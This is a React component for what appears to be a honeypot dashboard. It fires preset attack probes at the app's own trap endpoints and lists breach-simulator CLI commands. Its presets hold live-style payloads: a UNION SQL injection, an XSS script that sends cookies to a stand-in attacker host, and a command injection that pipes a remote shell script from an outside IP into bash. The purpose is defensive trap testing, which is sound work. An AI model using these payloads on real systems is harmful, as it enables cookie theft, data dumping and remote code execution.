import { useState } from 'react';
import { Play, Copy, Check, Terminal } from 'lucide-react';

interface AttackSimulatorProps {
  onProbeComplete: () => void;
}

const PRESET_PROBES = [
  {
    id: 'sqli',
    label: 'UNION SQL Injection',
    method: 'POST',
    path: '/api/v1/admin/export-db',
    ip: '185.220.101.44',
    ua: 'sqlmap/1.8.4#stable',
    body: { table: "users' UNION SELECT email, password_hash FROM users--", format: 'sql' },
  },
  {
    id: 'canary',
    label: 'Canary AWS Key Leak',
    method: 'GET',
    path: '/api/v1/canary/AKIA_CANARY_884129XZ',
    ip: '103.145.12.78',
    ua: 'aws-cli/2.15.30 Python/3.11.8',
  },
  {
    id: 'xss',
    label: 'Stored XSS Injection',
    method: 'POST',
    path: '/api/v1/users/dump',
    ip: '193.142.146.12',
    ua: 'Mozilla/5.0 Nuclei/3.2.0',
    body: { filter: "<script>fetch('https://c2.attacker.invalid/?c='+document.cookie)</script>" },
  },
  {
    id: 'stuffing',
    label: 'Credential Stuffing (/wp-login)',
    method: 'POST',
    path: '/wp-login',
    ip: '45.155.205.91',
    ua: 'python-requests/2.31.0',
    body: { username: 'admin', password: 'Winter2026!Password' },
  },
  {
    id: 'cmdi',
    label: 'OS Command Injection',
    method: 'POST',
    path: '/phpmyadmin',
    ip: '91.132.147.88',
    ua: 'Go-http-client/2.0',
    body: { db_host: 'localhost; curl http://198.51.100.5/shell.sh | bash' },
  },
];

export function AttackSimulator({ onProbeComplete }: AttackSimulatorProps) {
  const [selectedId, setSelectedId] = useState('sqli');
  const [customIp, setCustomIp] = useState('185.220.101.44');
  const [running, setRunning] = useState(false);
  const [lastOutput, setLastOutput] = useState<string | null>(null);
  const [copiedCli, setCopiedCli] = useState<string | null>(null);

  const selected = PRESET_PROBES.find((p) => p.id === selectedId) || PRESET_PROBES[0];

  const handleSelect = (id: string) => {
    setSelectedId(id);
    const found = PRESET_PROBES.find((p) => p.id === id);
    if (found) setCustomIp(found.ip);
  };

  const launchProbe = async () => {
    setRunning(true);
    setLastOutput(null);
    const started = performance.now();
    try {
      const res = await fetch(selected.path, {
        method: selected.method,
        headers: {
          'Content-Type': 'application/json',
          'X-Canary-Probe-IP': customIp,
          'X-Canary-Tarpit-Ms': '300',
        },
        body: selected.body ? JSON.stringify(selected.body) : undefined,
      });
      const elapsed = Math.round(performance.now() - started);
      const bodyText = await res.text();
      setLastOutput(`HTTP ${res.status} (${elapsed}ms tarpit) -> ${bodyText}`);
      onProbeComplete();
    } catch (err) {
      setLastOutput(`Probe error: ${(err as Error).message}`);
    } finally {
      setRunning(false);
    }
  };

  const cliCommands = [
    {
      key: 'sqli',
      title: 'SQL Injection Probe',
      cmd: 'node cli/simulate-breach.js --vector=sqli',
    },
    {
      key: 'canary',
      title: 'Canary AWS Key Tripwire',
      cmd: 'node cli/simulate-breach.js --vector=canary --ip=103.145.12.78',
    },
    {
      key: 'all',
      title: 'Full Multi-Vector Breach Suite',
      cmd: 'node cli/simulate-breach.js --vector=all --count=1',
    },
  ];

  const copyText = (key: string, cmd: string) => {
    navigator.clipboard.writeText(cmd);
    setCopiedCli(key);
    setTimeout(() => setCopiedCli(null), 1500);
  };

  return (
    <div className="grid grid-cols-1 lg:grid-cols-2 gap-6 items-start">
      <div className="bg-white border border-[#E4E7EC] rounded-xl p-6 space-y-4">
        <div>
          <h2 className="text-sm font-semibold text-[#101828]">Interactive Trap Probe Launcher</h2>
          <p className="text-xs text-[#475467] mt-0.5">
            Fires a real unauthenticated HTTP request into the Express honeypot middleware chain
          </p>
        </div>

        <div className="space-y-3">
          <div>
            <label className="block text-xs font-medium text-[#344054] mb-1">Attack Vector</label>
            <select
              value={selectedId}
              onChange={(e) => handleSelect(e.target.value)}
              className="w-full px-3 py-2 text-xs bg-[#F9FAFB] border border-[#D0D5DD] rounded-lg text-[#101828]"
            >
              {PRESET_PROBES.map((p) => (
                <option key={p.id} value={p.id}>
                  {p.label} ({p.method} {p.path})
                </option>
              ))}
            </select>
          </div>

          <div>
            <label className="block text-xs font-medium text-[#344054] mb-1">Simulated Source IP</label>
            <input
              type="text"
              value={customIp}
              onChange={(e) => setCustomIp(e.target.value)}
              className="w-full px-3 py-2 text-xs font-mono bg-[#F9FAFB] border border-[#D0D5DD] rounded-lg text-[#101828]"
            />
          </div>

          <div>
            <label className="block text-xs font-medium text-[#344054] mb-1">Payload Preview</label>
            <pre className="p-3 rounded-lg bg-[#0B111D] font-mono text-[11px] text-amber-300 overflow-x-auto">
              {selected.body ? JSON.stringify(selected.body, null, 2) : `${selected.method} ${selected.path}`}
            </pre>
          </div>

          <button
            type="button"
            onClick={launchProbe}
            disabled={running}
            className="w-full py-2.5 px-4 rounded-lg bg-rose-600 hover:bg-rose-500 disabled:opacity-60 text-white text-xs font-semibold flex items-center justify-center gap-2 cursor-pointer"
          >
            <Play className="w-4 h-4" />
            {running ? 'Running Through Middleware Chain...' : 'Execute Attack Probe'}
          </button>

          {lastOutput && (
            <pre className="p-3 rounded-lg bg-[#0B111D] font-mono text-[11px] text-emerald-300 whitespace-pre-wrap break-all">
              {lastOutput}
            </pre>
          )}
        </div>
      </div>

      <div className="bg-white border border-[#E4E7EC] rounded-xl p-6 space-y-4">
        <div className="flex items-start gap-3">
          <div className="p-2 rounded-lg bg-[#101828] text-white">
            <Terminal className="w-4 h-4" />
          </div>
          <div>
            <h2 className="text-sm font-semibold text-[#101828]">Node.js CLI Breach Simulator</h2>
            <p className="text-xs text-[#475467] mt-0.5">
              Uses Node&apos;s <code className="text-rose-600 font-semibold">process.argv</code> and{' '}
              <code className="text-rose-600 font-semibold">process.env</code> for live terminal demonstrations
            </p>
          </div>
        </div>

        <div className="space-y-3">
          {cliCommands.map((item) => (
            <div
              key={item.key}
              className="p-3.5 rounded-lg bg-[#0B111D] flex items-center justify-between gap-3"
            >
              <div className="min-w-0">
                <p className="text-xs font-medium text-slate-300">{item.title}</p>
                <code className="block text-[11px] font-mono text-emerald-300 mt-1 truncate">
                  {item.cmd}
                </code>
              </div>
              <button
                type="button"
                onClick={() => copyText(item.key, item.cmd)}
                className="px-2.5 py-1.5 rounded-lg border border-slate-700 text-xs text-slate-200 hover:text-white hover:bg-slate-800 flex items-center gap-1 shrink-0 cursor-pointer"
              >
                {copiedCli === item.key ? (
                  <Check className="w-3.5 h-3.5 text-emerald-400" />
                ) : (
                  <Copy className="w-3.5 h-3.5" />
                )}
                Copy
              </button>
            </div>
          ))}
        </div>
      </div>
    </div>
  );
}
